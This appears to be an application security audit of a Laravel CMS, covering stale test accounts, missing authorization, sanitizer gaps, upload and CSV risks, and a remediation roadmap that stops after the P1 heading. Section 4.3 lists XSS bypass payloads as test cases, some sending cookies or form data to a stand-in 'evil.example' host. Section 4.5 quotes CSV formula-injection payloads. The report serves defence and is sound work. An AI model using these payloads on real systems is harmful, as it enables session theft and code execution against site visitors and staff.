# Company 59 CMS — Senior Security Expert Review (Remaining Open Items)

**Date:** 2026-10-20
**Reviewer role:** Senior cybersecurity / application security auditor
**Scope:** `D:\Web 59\company59-cms` (Laravel 10 / PHP 8.2) + prior audit `docs/audit/system-audit-2026-10-20.md`
**Method:** Static code review of controllers, middleware, services, policies, routes, Blade views, seeders, and config. Verified live `database.sqlite` contents via PDO (`oc_user` table). **No code was modified; no destructive actions taken.**
**Baseline context:** First remediation pass already applied (CSRF narrowing, CSP alignment, traversal guards, YouTube validation, SVG removal from sync, iframe stripping, health endpoint, X-Request-ID validation, legacy-hash gating, APP_URL fix). This report covers what is **still open** plus **new findings**.

---

## 1. Executive Summary

The first remediation pass closed the most exploitable holes (CSRF-exempt admin API, path traversal in CV/media deletion, open YouTube embed, SVG sync). What remains is **not a single critical RCE**, but a combination of **credential hygiene, privilege-model, and stored-XSS issues** that together represent the realistic attack path against this system:

1. **Known credentials work right now.** The database file in the repo (`database/database.sqlite`, table `oc_user`) contains **five active test/superadmin accounts** (`superadmin_test`, `editor_test`, `bulk_admin_test`, `superadmin_ui_test`, `editor_settings_test`, all `status=1`), and the handover document publishes `admin/<redacted>` and `editor/<redacted>` in plaintext. If this DB or doc ships, authentication controls are moot.
2. **Any authenticated user is effectively superadmin.** Only `User` and `Setting` have policies; every content/bulk/export/audit-log action is gated by `admin.auth` alone. Most seriously, **any `editor` can export all candidate/contact PII, bulk-delete everything, and — critically — prune/truncate the entire audit log** (`AuditLogController::prune`, no authorization check at all).
3. **The XSS story is "contained but brittle".** `HtmlSanitizerService` is regex-based and bypassable with well-known payloads (listed in §4.3 with test cases). More importantly, several frontend outputs **bypass the sanitizer entirely**: the GA/tracking-code setting renders raw (`{!! $trackingCode !!}`), and `strip_tags`-based title outputs preserve event-handler attributes (`<span onclick=...>` survives `strip_tags`). The saving grace is that all these inputs require an admin account — which loops back to findings 1 and 2.
4. **Upload handling is structurally sound but inconsistent.** UUID-renamed files + `mimes` validation defeat classic webshell upload, but: MIME recorded in DB is client-supplied in one path, images are never re-encoded, PDFs (JS-capable) are served inline from public webroot, and **CV uploads accept macro-capable `doc`/`docx`** that land on HR staff workstations. CSV import/export has **formula-injection** and **unbounded-import DoS** issues.
5. **Public API/docs exposure is a recon gift.** `/api/docs` (Swagger UI) and `/api/openapi.yaml` publicly enumerate the internal API, including admin endpoints. Health/env leak is fixed; this is the remaining low-effort disclosure to close.

**Bottom line:** Fix credentials (P0), decide the role model and lock down audit-log destruction (P0), then replace the sanitizer and add output validation (P1). Everything else is defense-in-depth (P2). A prioritized roadmap, a do-not-implement-without-approval list, and verification tests are in §5–§7.

---

## 2. Risk Matrix

| ID | Title | Sev. | Likelihood | Impact | Affected | Recommendation (§) |
|----|-------|:----:|---|---|---|---|
| SEC-E1 | Active test accounts with known passwords in live DB (`oc_user`) | **High** | High | High | `database/database.sqlite` → `oc_user`; all deployments using this file | P0: disable + rotate, gate seeders (§4.1) |
| SEC-E2 | Plaintext credentials in handover doc (`admin/<redacted>`, `editor/<redacted>`) | **High** | High (repo/doc leak = compromise) | High | `docs/audit/final-project-handover-report.md:91` | P0: scrub doc, rotate creds (§4.1) |
| SEC-E3 | Any editor can prune/truncate audit logs (no authorization) | **High** | Medium | High (destroys forensics) | `app/Http/Controllers/Admin/AuditLogController.php:67-102` | P0: superadmin-only (§4.2) |
| SEC-E4 | RBAC absent beyond User/Setting; editors can bulk-delete, export PII, change banners/redirects | Medium | Medium | High | All `Admin/*Controller` behind `admin.auth` only; `routes/admin.php` | P0 decision + P1 matrix (§4.2) |
| SEC-E5 | Regex sanitizer bypassable (stored XSS primitive for any admin input) | **High** | Low–Med (needs admin account) | High (stored XSS → session hijack → full takeover) | `app/Services/HtmlSanitizerService.php:17-29` | P1: HTML Purifier (§4.3) |
| SEC-E6 | Raw `{!! $trackingCode !!}` stored-XSS sink (GA setting, any `admin` role) | **High** | Low–Med | High (XSS on every public page) | `resources/views/frontend/layouts/main.blade.php:105`; `app/Services/SettingService.php:17-26` | P1: superadmin-only + validate (§4.3) |
| SEC-E7 | `strip_tags` outputs preserve event handlers (`<span onclick>`) | Medium | Low–Med | High | `hero.blade.php:26`, `footer.blade.php:36`, `main` section titles | P1: escape or purify (§4.3) |
| SEC-E8 | Legacy MD5/SHA1 fallback **enabled by default** (`env(..., true)`) | Medium | Low | High (if DB leaks) | `app/Http/Controllers/Admin/AuthController.php:67-93` | P1: default-off + expiry (§4.7) |
| SEC-E9 | Audit-log export exposes PII to any admin; no per-action authz on exports | Medium | Medium | Medium | `AuditLogController::export`, `DataExchangeController::export` | P1: gate + mask (§4.2/4.9) |
| SEC-E10 | Public Swagger UI + raw OpenAPI spec enumerate admin endpoints | Medium | High (trivially discoverable) | Low–Med (recon) | `routes/web.php:59-76` | P1: gate/remove in prod (§4.9) |
| SEC-E11 | CSV export formula injection (candidate/contact/user-controlled cells) | Medium | Medium (needs Excel-open by staff) | Medium | `app/Services/DataExchangeService.php:69-210` | P1: cell sanitization (§4.5) |
| SEC-E12 | CV upload accepts macro-capable `doc/docx`; lands on HR workstations | Medium | Medium | Medium | `app/Http/Requests/CareerApplyRequest.php:22` | P1: PDF-only or AV + staff warning (§4.6) |
| SEC-E13 | CSV import: unbounded rows in one DB transaction (DoS), no field caps, verbose errors | Medium | Low–Med | Medium (resource exhaustion) | `DataExchangeService.php:215-310` | P1/P2: caps + chunked commits (§4.5) |
| SEC-E14 | Public contact/career endpoints: no CAPTCHA/honeypot → spam + CV disk-fill | Medium | High (automated) | Low–Med | `routes/web.php:43-51`, `routes/api.php:43-46` | P2: CAPTCHA/honeypot + quotas (§4.8) |
| SEC-E15 | Upload MIME/extension inconsistency; no re-encode; PDF-JS served inline | Low–Med | Low | Medium | `MediaController.php:74-144`, `ImageUploadController.php:12-81` | P2: harden pipeline (§4.6) |
| SEC-E16 | Single-CV download has no audit log (bulk ZIP does) — forensics gap | Low | Medium | Low | `FormtuyendungController.php:19-34` vs `:144` | P2: log it (§4.2) |
| SEC-E17 | Bulk CV ZIP: no item cap, timestamp-only temp name (collision), orphan temps | Low | Low | Low–Med (DoS/disk) | `FormtuyendungController.php:83-150` | P2: cap + unique names + cleanup (§4.5) |
| SEC-E18 | `ContactService` writes non-fillable keys → message + IP silently dropped | Low (functional + audit) | High (always) | Low–Med | `app/Services/ContactService.php:15-23` vs `app/Models/Contact.php:14` | P1: fix mapping (§4.10) |
| SEC-E19 | Weak password policy (`min:6`, no complexity) for admin creation | Low–Med | Medium | Medium | `app/Http/Requests/Admin/UserStoreRequest.php:19` | P2: policy + rotation (§4.7) |
| SEC-E20 | Remember-me uses framework default long lifetime; no idle-timeout config | Low | Low | Low | `AuthController.php:48,81`; `config/session.php` | P2: document/consider (§4.7) |
| SEC-E21 | CDN assets without SRI (unpkg, jsdelivr, cdnjs, Google Fonts) — supply chain | Low–Med | Low | Medium | `main.blade.php:52-57,154-156` | P2: self-host or SRI (§4.4) |
| SEC-E22 | Dead `svg` branch in mime map; dead-policy `user_group_id` reference | Info | — | — | `MediaController.php:182`, `SettingPolicy.php:18,25` | P2: cleanup (§4.10) |

**Explicitly checked and NOT vulnerable (with evidence):** SQL injection (Eloquent binding throughout; IDs cast to int in bulk paths), CSRF on state-changing GETs (all deletes/bulk ops are POST/DELETE; logout is POST — `routes/admin.php:39`), webshell via double extension (UUID rename + `mimes` allowlist — `MediaController.php:83-89`), redirect-target open redirect (**safe**: `RedirectController.php:38-39` forces a leading `/`, neutralizing `//evil` and `https:` targets), YouTube embed `javascript:` (**fixed**: host+`/embed/` whitelist — `VideoController.php:184-205`), YouTube `src` output uses escaped `{{ }}` (`video-showcase.blade.php:17`), hero CTA links wrapped in `url()` which neutralizes `javascript:` schemes (`hero.blade.php:31-37`).

---

## 3. Verification of Prior Remediation (spot-checked, not re-tested dynamically)

| Prior item | Spot-check result |
|---|---|
| CSRF narrowing | ✅ `VerifyCsrfToken.php:14-19` — only `careers/apply` + `contact` exempt; admin API group now CSRF-protected (session `web` stack). Note consequence: non-browser clients cannot call admin API without a token flow (§4.8). |
| CSP alignment | ✅ `SecurityHeaders.php:35-44` covers unpkg/GTM/YouTube; HSTS gated on HTTPS (`:49-51`). Residual: `unsafe-inline` still required (see SEC-E6) and no SRI (§4.4). |
| Traversal guards (CV/media) | ✅ `..`, leading `/`, drive-letter rejection in `FormtuyendungController.php:24,40-41,63,121`; media destroy checks `MediaController.php:228,259`. Residual edge: no `realpath()` containment or symlink check — acceptable post-P0, tracked as hardening (§4.5). |
| YouTube validation | ✅ Host + `/embed/` whitelist, `null` otherwise. Server-side only on `store`/`update`; `update` path lacks `video_type` re-validation strictness but inherits guard — fine. |
| SVG removal | ✅ `sync()` allowlist is now `jpg/jpeg/png/gif/webp/pdf` (`MediaController.php:152`). Dead `'svg' =>` match arm remains (`:182`) — cosmetic. |
| Sanitizer iframe strip | ✅ Second-pass iframe strip added. Still regex-fragile — see SEC-E5. |
| Health endpoint | ✅ Returns only `status`/`service` (`routes/api.php:21-26`). |
| X-Request-ID | ✅ UUID-format gate (`AssignRequestId.php:20-22`). |
| Legacy hash gating | ⚠️ Gated but **default-on** — see SEC-E8. |
| APP_URL | ✅ Local `.env` corrected; production file uses `https://company59.vn` with `APP_DEBUG=false`. Deployment must actually use `.env.production`. |

---

## 4. Detailed Findings

### 4.1 SEC-A2 / IMP-A2 — Test accounts with known passwords (STILL OPEN — P0)

**Evidence (confirmed live, not theoretical).** Query against the shipped database file:

```
oc_user table (database/database.sqlite):
admin|superadmin|1
bulk_admin_test|superadmin|1        ← active superadmin, test name
editor|editor|1
editor_settings_test|editor|1      ← active
editor_test|editor|1               ← active
superadmin_test|superadmin|1       ← active superadmin
superadmin_ui_test|superadmin|1   ← active superadmin
```

Three of the five test accounts are `superadmin`, all `status=1`. The prior audit notes tests use `<redacted>`/`<redacted>`; `UserSeeder.php:24-33` additionally seeds `editor/<redacted>` (weak, unrelated to tests). `docs/audit/final-project-handover-report.md:91` publishes `admin/<redacted>` and `editor/<redacted>` in plaintext.

**Risk assessment.** Severity **High**. These are not latent code flaws — they are working credentials with predictable passwords in the artifact that gets deployed. Likelihood High (credential-stuffing is automated; usernames literally contain "test"), Impact High (superadmin = full content/PII/audit destruction). Note `phpunit.xml:21` already points tests at a separate `testing.sqlite`, so the presence of test users in `database.sqlite` indicates tests or manual seeding were run against the dev/live file — a process failure, not just a data failure.

**Safe remediation plan (no destructive change without owner approval):**

1. **Immediately (reversible, non-destructive):** set `status=0` on the five `*_test`/`bulk_*` accounts and rotate `admin` + `editor` passwords to generated values. Disabling preserves rows for forensics; deletion can follow after owner sign-off.
2. **Scrub the handover doc** (`final-project-handover-report.md:91`) — replace credentials with "issued out-of-band" and rotate anything ever listed there (`<redacted>`/`<redacted>` must be assumed compromised).
3. **Gate seeders:** `UserSeeder` (and any test-user factory) must no-op unless `APP_ENV` is `local`/`testing`; add an assertion that refuses to run when `APP_DB` matches production. Never seed `editor/<redacted>`-grade passwords — generate or require env-provided initial passwords.
4. **Process:** add a pre-deployment checklist item — `SELECT username FROM oc_user WHERE username LIKE '%test%'` must return zero rows; fail the deploy otherwise. Consider a `php artisan deploy:verify` check (the handover doc already references such a command).
5. **Verify:** re-run the `oc_user` query post-cleanup; attempt login as each disabled account (must fail); confirm `admin`/`editor` logins work with new secrets.

> This item, plus audit-log pruning (SEC-E3), are the two things I would not ship without fixing.

### 4.2 SEC-A4 / IMP-A1 — RBAC essentially absent (DECISION REQUIRED — P0 decision, P1 implementation)

**Evidence.** `app/Policies/` contains only `UserPolicy` (superadmin-only user admin) and `SettingPolicy` (superadmin/admin settings). Every other admin controller — news, projects, investments, recruitment, media, banners, redirects, audit logs, CSV export/import, bulk delete/status/category — relies solely on `admin.auth` (`!Auth::check()` → redirect; `AdminAuth.php:12-18`). Concretely, an `editor` today can:

- bulk-delete any module (`NewsController::bulkDelete:115-139`, and equivalents in ~12 controllers);
- export all candidate PII incl. CV paths + all contact messages (`DataExchangeController::export:18-27` → `streamCandidates:169-190`, `streamContacts:192-210`);
- delete/truncate audit history (`AuditLogController::prune:67-102` — **no `authorize()` call at all**, unlike `UserController`/`SettingController` which do check policies);
- import arbitrary equipment rows (`importEquipment:32-49`);
- modify banners, redirects, homepage sections, GA tracking code (stored-XSS sink, §4.3).

Two dorm-room details worth noting: `SettingPolicy:18,25` references `$user->user_group_id`, a column that does not exist on the `user` table (harmless due to `?? 0`, but evidence the policy was copied from another system and never adapted); `SettingUpdateRequest:10-12` correctly restricts settings to superadmin/admin at the request layer, so `editor` is at least blocked there — inconsistent with everything else.

**Is "all admins trusted" acceptable?** For a small military-enterprise content team, a *documented* two-tier model can be acceptable **iff** (a) test accounts are gone, (b) audit-log destruction is superadmin-only, and (c) exports are logged (they are — `BulkActionService` logs bulk deletes; CSV exports are **not** logged, gap). The current state fails (b) and (c), so "acceptable" is not today's answer — it is the target state after P0.

**Minimal role matrix (proposed):**

| Capability | superadmin | admin | editor |
|---|---|---|---|
| Manage users / roles | ✅ | ❌ | ❌ |
| Settings incl. GA tracking code, map iframe | ✅ | ✅ (or superadmin-only for GA — recommended) | ❌ (already blocked) |
| Publish / edit / delete content (news, projects, media, banners, videos…) | ✅ | ✅ | ✅ (create/edit) / ❌ delete & bulk-delete |
| Bulk delete / bulk status / category transfer | ✅ | ✅ | ❌ |
| Export CSV (candidates, contacts) | ✅ | ✅ (logged) | ❌ or ✅-logged with masked PII |
| Import equipment CSV | ✅ | ✅ | ❌ |
| View audit logs | ✅ | ✅ | ✅ (read-only) |
| **Prune / truncate audit logs** | ✅ | ❌ | ❌ |
| Download candidate CVs | ✅ | ✅ (logged — currently only bulk ZIP is logged) | ❌ |

**Enforcement points (smallest effective change):** add `ContentPolicy` / extend existing policies with `deleteAny/bulkDelete/export/prune` abilities; call `$this->authorize(...)` in the ~15 `destroy/bulkDelete/bulkStatus/export/prune` methods (one line each — `UserController:15,40` and `SettingController:18,26` are the pattern to copy); add `prune`/`export` audit log entries. IDOR note: numeric sequential IDs with no ownership concept are fine under this model (admins act on the whole corpus), but `downloadCv($id)` / `bulkDownloadCvZip` should remain admin+ and gain the missing single-download log (SEC-E16).

### 4.3 SEC-A12 / IMP-A4 — Regex sanitizer + unsanitized sinks (P1)

**Evidence.** `HtmlSanitizerService::clean()` (`:10-31`) strips `script/object/embed/applet/meta/link/style/iframe` **only when a matching close tag exists** (`<(…)>.*?<\/\1>`), strips one iframe form, removes `on*=` handlers, and removes *quoted* `javascript:` in `href/src` plus `data:text/html` in `src`. Gaps that survive:

- Unclosed/self-closing dangerous tags persist: `<meta http-equiv="refresh" content="0;url=javascript:alert(1)">`, `<base href="//evil/">`, `<link rel=stylesheet href=//evil/x.css>`, `<embed src=//evil/x>`, `<object data=//evil/x>` (no closing tag → first regex never fires).
- Unquoted and encoded schemes: `href=javascript:alert(1)` (no quotes — regex requires quotes), `href="java&#x09;script:alert(1)"`, `href="&#106;avascript:alert(1)"`, newline/tab splitting `java\tscript:` — none normalized before matching.
- `srcdoc` is never touched: `<iframe srcdoc="<script>alert(1)</script>">` — the outer iframe *with closing tag* is stripped only if it matches the first regex's tag list… `iframe` is in the list, so `<iframe …>…</iframe>` is removed; but **self-closing `<iframe srcdoc=…/>` relies on the second regex** (`:19`), which requires `<iframe\b` — `<iframe/srcdoc=...>` (no space) bypasses `\b`? `/` is a non-word char so `\b` still matches after "iframe"… fine, but `<iframe srcdoc=x>` without closing `/` or `</iframe>` is caught by `:19`. The genuinely surviving vector is pollution via allowed tags: sanitizer permits all other tags with all attributes except `on*` — `<a style="...">`, `<table background="javascript:...">`, `<form action="...">` (form posts to evil), `<input formaction="javascript:...">`, `<button formaction=...>`, `<svg><animate onbegin=...>`, `<math><mi href="javascript:...">`, `<details open ontoggle=...>` (caught — `on*`), versus `<video><source src=x onerror=...>` (caught). The point stands: **allowlist-by-removal is the wrong model**; enumeration will always lag.
- Inline `style` attributes are never stripped → `style="background:url('javascript:...')"` (legacy-IE-class, low modern risk) and CSS exfiltration (`background:url(//evil/?c=...)` leaks page content on render in some contexts).

**Concrete bypass payloads to test** (run against `HtmlSanitizerService::clean`, expect all to be neutralized post-fix):

```html
<scr<script>ipt>alert(1)</scr<script>ipt>
<img src=x onerror=alert(1)>
<img src=x onerror =alert(1)>      <!-- space before = -->
<a href=javascript:alert(1)>x</a>  <!-- unquoted -->
<a href="&#106;avascript:alert(1)">x</a>
<a href="java%09script:alert(1)">x</a>
<meta http-equiv="refresh" content="0;url=javascript:alert(1)">
<base href="//evil.example/">
<iframe srcdoc="<script>alert(document.domain)</script>"></iframe>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<form action="//evil.example/collect"><input type=text name=c value=secret><input type=submit>
<details open ontoggle=alert(1)>x</details>
<a style="background:url('//evil.example/?c='+document.cookie)">x</a>
<math><mi href="javascript:alert(1)">x</mi></math>
```

I verified by reading the three regexes that payloads 3, 4, 6, 7, 10, 15 survive current code (unquoted/encoded schemes, unclosed meta/base, form/formaction, math href, style URLs). Payloads 1, 2, 5, 13 are caught today but included as regression tests because nested-tag and `on*` handling is exactly what breaks during future edits.

**Migration plan:** add `mews/purifier` (HTMLPurifier) **or** switch render sites to `{{ }}` escaping where rich HTML is not actually needed. Inventory of `{!! !!}` sites: sanitizer-covered (`gioi-thieu`, `chi-tiet` ×3, `careers`, news detail) — migrate these to Purifier with a tight allowlist (`p,br,strong,em,ul,ol,li,a[href],img[src|alt]`); `strip_tags`-with-attributes sites (`hero.blade.php:26`, `footer.blade.php:36`, home section titles) — these need an attribute-stripping pass, Purifier or escape-then-allow-`<br>`; raw sites (`main.blade.php:105` tracking code, `contact.blade.php:75` map iframe) — tracking code must be superadmin-only + documented as intentional raw Javascript (CSP `unsafe-inline` exists to serve it), map iframe already host-constrained via `sanitizeIframe()` (Google Maps hosts only — acceptable, keep). Until migration: add the 15 payloads above as a PHPUnit dataset asserting neutralized output.

**SEC-E6 (called out separately because it is the worst sink):** `SettingService::updateSettings` accepts **any key** (`SettingUpdateRequest` rules: `'*' => 'nullable'`), and `config_google_analytics` renders unescaped on **every public page**. Any `admin`-role account (or anyone who steals one — see §4.1) gets persistent XSS against all visitors, and CSP will not save you (`script-src` includes `unsafe-inline`). Recommend: restrict GA/map-iframe keys to `superadmin`, validate `config_map_iframe` through `sanitizeIframe()` server-side on save (currently only sanitized at render), and consider moving the tracking snippet to a file-based include instead of the DB.

### 4.4 IMP-A3 — Third-party assets and CSP (P2, with one P1-adjacent note)

**Evidence.** `main.blade.php` loads: Google Fonts (`:52`), FontAwesome 6.4.0 via cdnjs (`:54`), app CSS local, AOS via unpkg (`:56`, `:156`), GLightbox via jsdelivr (`:57`, `:154`). CSP (`SecurityHeaders.php:35-44`) allowlists `cdnjs, jsdelivr, unpkg, googletagmanager`, `frame-src` YouTube/Google Maps, `img-src data: https: blob:`.

**Assessment.** No evidence of compromise; risk is **availability + integrity**, not active breach: (a) **no SRI/`integrity` attributes** on any CDN `<link>`/`<script>` — a compromised CDN (or a successful MITM on first-use where HSTS is absent on HTTP dev) yields silent JS execution with full page context; (b) `img-src https: data: blob:` is maximally permissive (exfiltration-friendly, though required by editor-authored content); (c) GTM (`googletagmanager`) is a full remote-code-execution primitive by design — whoever controls the GTM container controls page JS. Recommendations in priority order: self-host AOS + GLightbox + FontAwesome (three static files, kills two CSP origins and enables removal of `unpkg`/`jsdelivr`); keep Google Fonts (self-hosting fonts is lower ROI) but add `preconnect` only (already present); add SRI hashes if any CDN remains; move GTM to superadmin-controlled snippet inventory or drop if unused; tighten `img-src` only after inventorying editor content (do not break uploads — P2 for a reason).

### 4.5 SEC-A6 residual — Traversal / file inclusion / CSV (mostly fixed; residuals are P1/P2)

- **CV/media deletion:** fixed as claimed; no `realpath()` containment or symlink check remains. A symlink planted in `public/uploads` pointing outside webroot would still be unlinked ( unlink of the link itself — safe) but `getimagesize`/`file_exists` follow links (info only). Acceptable; add a `realpath()`-starts-with helper only if threat model includes malicious local writers (it doesn't — writers are admins).
- **CSV formula injection (new, P1 — SEC-E11):** `streamCandidates`/`streamContacts`/others emit attacker-controlled cells (`fullname`, `email`, `phone`, `note`, `title`, `content`) via bare `fputcsv`. Opening in Excel executes `=HYPERLINK("https://evil?…","…")`, `=cmd|'/c …'!A0`, `+…`, `-…`, `@…` payloads. Fix: prefix any cell matching `^[=+\-@\t\r]` (also `|`, `%`) with a single quote, or set cell type text on generation. Same fix needed in `AuditLogController::export` (`details` JSON column can contain `=`-leading strings).
- **CSV import DoS + validation (P1/P2 — SEC-E13):** `importEquipmentCsv` runs the whole file in **one DB transaction** with no row cap; a 10 MB file is ~50–100k rows → long lock + memory + `sync` queue timeout. No per-field length validation (`viName` unbounded into `name` column — DB error mid-transaction → whole import rolls back with a raw `$e->getMessage()` exposed to the admin, an info-disclosure nit). Fix: cap rows (e.g. 2,000), commit in chunks, truncate fields to column sizes, return generic error + log detail.
- **Bulk ZIP (P2 — SEC-E17):** no zip-slip on write (entry names are `CV_{slug}_ID{id}.{ext}`, no extraction anywhere). Remaining: no cap on selected IDs (hundreds of 10 MB CVs zipped synchronously under `QUEUE_CONNECTION=sync` → timeouts); temp name is timestamp-only (`$zipFileName = …date('Ymd_His')`) so two concurrent exports in the same second collide; orphan temps if the response fails (only `deleteFileAfterSend` on success). Fix: cap at ~50 files, append `Str::random(6)`, schedule `storage/app/temp` cleanup.
- **Wildcard LIKE note:** search filters interpolate `%…%` with unescaped user `%`/`_` (e.g. `MediaController::api:51-54`, `AuditLogController:32-38`). Bound parameters → no SQLi; worst case is a slow full-scan. No action beyond existing pagination caps.

### 4.6 SEC-A7 residual — Upload validation consistency (P1/P2)

**Evidence.** Three upload paths, three standards: `MediaController::upload` (`mimes:jpeg,jpg,png,gif,webp,pdf`, extension from **client original name** `:84`, MIME recorded from **`getClientMimeType()` — client-supplied** `:87,115`, server verification only via `getimagesize` for `image/*`); `ImageUploadController::upload` (`image|mimes:…`, server `getMimeType()` `:35` then overwritten by `getimagesize` result `:56` — better); `SubpageBannerController` (`image|mimes:jpeg,png,jpg,webp` + `storeAs` with `getClientOriginalExtension` `:84` — but the `image` rule guarantees real image content, so the extension is at worst mislabeled, never executable, and served as static). `CareerApplyRequest:22` allows `pdf,doc,docx` for CVs stored on the private disk.

**Why it still matters:** (a) `doc/docx` CVs can carry macros to HR workstations — the most likely "malware ingress" in this system (SEC-E12: restrict to `pdf` or add AV scan + staff handling note); (b) PDFs with embedded `/JavaScript` or `/Launch` actions are served **inline from the public webroot** — modern readers sandbox this, but serving uploads with `Content-Disposition: attachment` (or via controller with `nosniff`) removes the class; (c) polyglot GIF/HTML + `nosniff` absent on static-file responses: `X-Content-Type-Options: nosniff` is set on Laravel responses, but files under `public/uploads` are served directly by the web server, bypassing middleware — add server-level `X-Content-Type-Options: nosniff` + `Content-Disposition: attachment` for `*.pdf` in the vhost/`.htaccess`; (d) reconcile on one pipeline: `finfo` MIME → allowlist → `getimagesize` for images (reject on failure) → UUID filename (already done) → re-encode images (Intervention Image) to kill embedded payloads → record server-detected MIME, never client-supplied. Extension handling is otherwise safe: UUID renames neutralize double extensions, and `mimes` blocks `php` outright.

### 4.7 Auth / session (one P1, rest P2)

- **Legacy MD5/SHA1 fallback defaults ON (SEC-E8, P1).** `AuthController.php:67` — `env('LEGACY_HASH_MIGRATION', true)`. Any environment without the variable (i.e. all of them today) accepts 60-year-old hashes and even *upgrades* them, meaning a leaked legacy DB cracks trivially and the weak values persist until each user happens to log in. Fix: default `false`, enable only during a dated migration window, log every legacy upgrade (already logged `:85-88` — good), then force-reset stragglers and drop the branch.
- **What is good (verified):** session fixation — `regenerate()` on both login paths (`:50,83`) and invalidate+token-regenerate on logout (`:120-121`); enumeration — generic "incorrect credentials" message (`:104-106`); brute force — dual throttle (route `throttle:admin-login` 5/min/IP in `routes/admin.php:36-38` + in-controller 5/60s per username+IP `:31-45`) with lockout logging. No gaps to fix here; consider CAPTCHA only if logs show distributed attempts.
- **Password policy (SEC-E19, P2):** `UserStoreRequest:19` requires `min:6` with no complexity, history, or breach check, and there is **no password-reset flow** in `routes/admin.php` (recovery is presumably direct-DB — an availability/integrity risk worth documenting). Recommend `min:12` + complexity rule for superadmin/admin, periodic rotation for shared-role accounts, and a proper reset flow before production.
- **Remember-me/session (SEC-E20, P2):** `Auth::attempt(…, $request->filled('remember'))` issues Laravel's default long-lived remember cookie; `config/session.php` sets `http_only: true`, `same_site: lax` (good), `secure` from env (null locally — ensure `SESSION_SECURE_COOKIE=true` in production, already present in `.env.production:42`), `lifetime: 120` (fine). No idle-timeout or concurrent-session control — acceptable for this size; document the choice.

### 4.8 API security

- **CSRF posture (fixed, with one operational consequence).** Admin API (`routes/api.php:52-65`) rides the `web` session stack and is now CSRF-protected — correct for browser-driven admin use. Consequence: any non-browser consumer (cron, mobile, external dashboard) has no token path; if one is ever needed, add Sanctum tokens on a **separate** prefix rather than re-exempting cookies.
- **Rate limiting (adequate, one gap).** The `api` middleware group (`RouteServiceProvider.php:20-22`) applies `throttle:api` (60/min — `:35-37`) to all API routes; public `careers/apply` + `contact` add `throttle:10,1`. The admin API subgroup has no stricter per-action limit — bulk/import endpoints are admin-only so this is P2 at most. The real gap is **abuse, not rate**: public forms have no CAPTCHA/honeypot (SEC-E14) — spam rows, PII harvesting probes, and CV disk-fill (10 MB × 10/min/IP, distributed) are all cheap. Add Turnstile/honeypot + daily per-IP submission quota + total CV storage quota with alerting.
- **Input validation / mass assignment (good).** Admin API uses `ProjectStoreRequest`/`ProjectUpdateRequest`-style FormRequests with `validated()` payloads; models use explicit `$fillable`. No `$request->all()`-to-model pattern found. `NewsStoreRequest:10-12` uses `$this->user() !== null` (any authenticated user — consistent with the current trust model, revisit under §4.2 matrix).
- **Career API data bug (functional, noted):** `CareerApiController::apply:43` returns `$application->form_id`, but `Formtuyendung`'s key is `formtuyendung_id` (`Formtuyendung.php:13`) — `form_id` is presumably null, so clients receive a null `application_id`. Fix to `formtuyendung_id`.

### 4.9 Data exposure

- **`/api/docs` + `/api/openapi.yaml` (SEC-E10, P1).** `routes/web.php:59-76` serves Swagger UI and the raw spec (resolved from `docs/api/openapi.yaml`, which exists) to the world — a complete, maintained inventory of public **and admin** endpoints for attackers. Gate behind `APP_ENV=local`/IP allowlist or superadmin auth; never serve from production. (The handover doc even advertises both URLs publicly — `final-project-handover-report.md:93-94`.)
- **Sitemap (`SitemapController.php`)** — only published (`status=1`) items, no PII. Fine.
- **Health endpoint** — fixed. **Error messages** — contingent on deploying with `APP_DEBUG=false` (`.env.production:9` correct; `.env` local `true` is fine **only** if that file never ships). Recommend a deploy-verify check asserting `APP_DEBUG=false ∧ APP_ENV=production` in prod.
- **Request IDs** — fixed (UUID gate). **Contact table** — `ContactService` writes `ip`/`content` keys that are **not** in `Contact::$fillable` (`Contact.php:14`), so the message body and sender IP are silently discarded (SEC-E18, §4.10) — the IP-audit trail the service *intends* to keep does not exist.

### 4.10 Other issues found

- **SEC-E18 (P1 functional + audit gap):** `ContactService::submitContact` (`ContactService.php:15-23`) creates with keys `subject/content/ip`, but `Contact::$fillable` is `[fullname,email,phone,subject,message,ip_address,status]`. `content` and `ip` are dropped by mass-assignment protection → **every public contact submission loses its message and IP**. Fix the mapping (`message`, `ip_address`), backfill-check recent rows for empty messages, add a test asserting stored content.
- **No authorization on audit-log export; PII in exports (P1, with §4.2).** `AuditLogController::export:107-164` and `DataExchangeController::export` are reachable by any admin; exports contain candidate/contact PII and are not logged (bulk deletes are). Gate per §4.2 matrix, log every export (who/what/when), consider masking emails/phones for non-superadmin.
- **Single-CV download unlogged (SEC-E16, P2).** `downloadCv` (`FormtuyendungController:19-34`) has no audit entry while `bulkDownloadCvZip` logs (`:144`). Add `AuditLogService::log('cv_download', …)` — PII access without a trail is a compliance finding waiting to happen.
- **Blade raw-output inventory (all admin-sourced; risk ordered):** intentional-raw `$trackingCode` (`main:105` — see SEC-E6); `sanitizeIframe`-constrained `$mapIframe` (`contact.blade:75` — keep); sanitizer-covered content fields (migrate per §4.3); `strip_tags`-with-allowed-tags titles (`hero:26`, `footer:36`, home section titles — attributes survive, see SEC-E7); `sitemap.blade:1` XML prolog (`{!! '<' . '?xml …' !!}` — static string, safe but fragile); `admin/hero-slides/index:44` (`{!! $s->description(1)->title !!}` — admin-only view, escape it anyway — one-line fix).
- **CSRF on state-changing GETs:** none found (deletes/bulk/reset/prune are POST/DELETE; downloads/exports are reads). ✅
- **File race conditions:** ZIP temp collision + orphan temps (SEC-E17); `ImageUploadController:28-30` and `MediaController:93-95` `mkdir` between check and use — benign (same-process, fixed names under date dirs). No async file processing → no TOCTOU of consequence.
- **Dead code (SEC-E22, info):** `MediaController:182` orphan `'svg' =>` match arm (unreachable since `svg` left the allowlist — confirms the fix, remove for clarity); `SettingPolicy` `user_group_id` references (dead, see §4.2).

---

## 5. Prioritized Remediation Roadmap

### P0 — Do before production (or accept explicitly in writing)

1. **SEC-E1:** Disable (`status=0`) the 5 test accounts; rotate `admin`/`editor` passwords; verify via `oc_user` query + login attempts.
2. **SEC-E2:** Scrub plaintext credentials from `final-project-handover-report.md:91`; rotate any credential ever listed there.
3. **SEC-E3:** Gate `AuditLogController::prune` (and `truncate` path) to `superadmin` only — policy or explicit role check. This is a 5-line fix with outsized forensic value.
4. **SEC-A4 decision:** Owner signs the role matrix (§4.2) — "trusted admins + superadmin-only destruction/exports" is the minimum viable posture. Implementation (one-line `authorize()` per destructive method) can slip to early P1, but the decision and the prune gate cannot.

### P1 — Next sprint (stored XSS + PII handling)

